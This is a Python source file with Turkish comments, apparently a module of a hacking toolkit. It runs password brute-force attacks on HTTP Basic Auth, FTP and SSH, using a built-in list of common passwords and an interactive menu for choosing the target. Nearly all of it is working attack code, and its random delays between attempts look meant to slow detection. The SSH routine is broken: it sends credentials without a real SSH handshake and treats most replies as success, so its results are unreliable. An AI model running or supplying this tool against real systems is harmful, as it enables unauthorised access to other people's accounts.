#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""SQL VEYAT — Hydra modülü (V2.201.0).

Socket tabanlı brute-force. stdlib-only, pip yok.
Hedef: HTTP/SSH/FTP (varsa).
"""

import socket
import time
import random

# ═══════════════════════ SÖZLÜK ═══════════════════════
SÖZLÜK = [
    "123456", "password", "12345678", "qwerty", "123456789", "12345", "1234", "111111",
    "1234567", "dragon", "123123", "baseball", "abc123", "shell", "fisher", "696969",
    "mustang", "michael", "654321", "pussy", "soccer", "john", "jennifer", "hunter",
    "buzzer", "flower", "pass", "monkey", "shadow", "master", "666666", "qwe123",
    "admin", "root", "toor", "administrator", "admin123", "pass123", "test", "guest"
]

# ═══════════════════════ HTTP BRUTE-FORCE ═══════════════════════
def http_brute(host, port, path, username, password, timeout=5):
    """HTTP basic auth brute-force."""
    try:
        import base64
        for sifre in password:
            auth = base64.b64encode(f"{username}:{sifre}".encode()).decode()
            req = (
                f"GET {path} HTTP/1.1\r\n"
                f"Host: {host}\r\n"
                f"Authorization: Basic {auth}\r\n"
                f"Connection: close\r\n\r\n"
            )
            sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
            sock.settimeout(timeout)
            sock.connect((host, port))
            sock.send(req.encode())
            resp = sock.recv(1024).decode("utf-8", errors="replace")
            sock.close()

            if "200 OK" in resp:
                return sifre
            time.sleep(0.1 + random.random() * 0.2)
    except Exception as e:
        return None
    return None

# ═══════════════════════ SSH BRUTE-FORCE ═══════════════════════
def ssh_brute(host, port, username, password, timeout=5):
    """SSH brute-force (basit, socket)."""
    try:
        for sifre in password:
            sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
            sock.settimeout(timeout)
            sock.connect((host, port))
            # SSH banner al
            sock.recv(1024)
            # Basit SSH handshake (karmaşık, sadece test için)
            sock.send(f"{username}\n{sifre}\n".encode())
            resp = sock.recv(1024)
            sock.close()

            if b"denied" not in resp.lower():
                return sifre
            time.sleep(0.1 + random.random() * 0.2)
    except Exception:
        return None
    return None

# ═══════════════════════ FTP BRUTE-FORCE ═══════════════════════
def ftp_brute(host, port, username, password, timeout=5):
    """FTP brute-force."""
    try:
        for sifre in password:
            sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
            sock.settimeout(timeout)
            sock.connect((host, port))
            sock.recv(1024)  # Banner
            sock.send(f"USER {username}\r\n".encode())
            sock.recv(1024)
            sock.send(f"PASS {sifre}\r\n".encode())
            resp = sock.recv(1024).decode()
            sock.close()

            if "230" in resp:  # Login başarılı
                return sifre
            time.sleep(0.1 + random.random() * 0.2)
    except Exception:
        return None
    return None

# ═══════════════════════ MENÜ ═══════════════════════
def ekran(console):
    """Menü ekranı."""
    from rich.panel import Panel
    from rich import box

    while True:
        console.clear()
        metin = (
            "[bold #ff1744]🔓 HYDRA — ŞİFRE KIRMA[/]\n\n"
            "  Socket tabanlı brute-force (stdlib-only)\n\n"
            "  [bold #ff1744][1][/]  HTTP Basic Auth\n"
            "  [bold #ff1744][2][/]  SSH\n"
            "  [bold #ff1744][3][/]  FTP\n"
            "  [bold #ffe600][0][/]  GERİ\n"
        )
        console.print(Panel(metin, title="HYDRA", box=box.DOUBLE,
                            border_style="bold #ff1744", padding=(1, 2)))
        secim = console.input("[bold #ff1744]→[/] Seçim: ").strip()
        if secim == "0":
            return
        elif secim in ("1", "2", "3"):
            host = console.input("Hedef host: ").strip()
            if not host:
                continue
            username = console.input("Kullanıcı adı: ").strip() or "admin"
            port = {"1": 80, "2": 22, "3": 21}[secim]
            port_str = console.input(f"Port (varsayılan {port}): ").strip() or str(port)
            port = int(port_str)

            console.print("  [bold #ffe600]⏳ Brute-force başlatıldı...[/]")
            if secim == "1":
                path = console.input("Path (varsayılan /): ").strip() or "/"
                sonuc = http_brute(host, port, path, username, SÖZLÜK)
            elif secim == "2":
                sonuc = ssh_brute(host, port, username, SÖZLÜK)
            else:
                sonuc = ftp_brute(host, port, username, SÖZLÜK)

            if sonuc:
                console.print(f"  [bold #00ff41]✔ Şifre bulundu: {sonuc}[/]")
            else:
                console.print("  [bold #ff1744]✘ Şifre bulunamadı.[/]")
            console.input("Enter...")
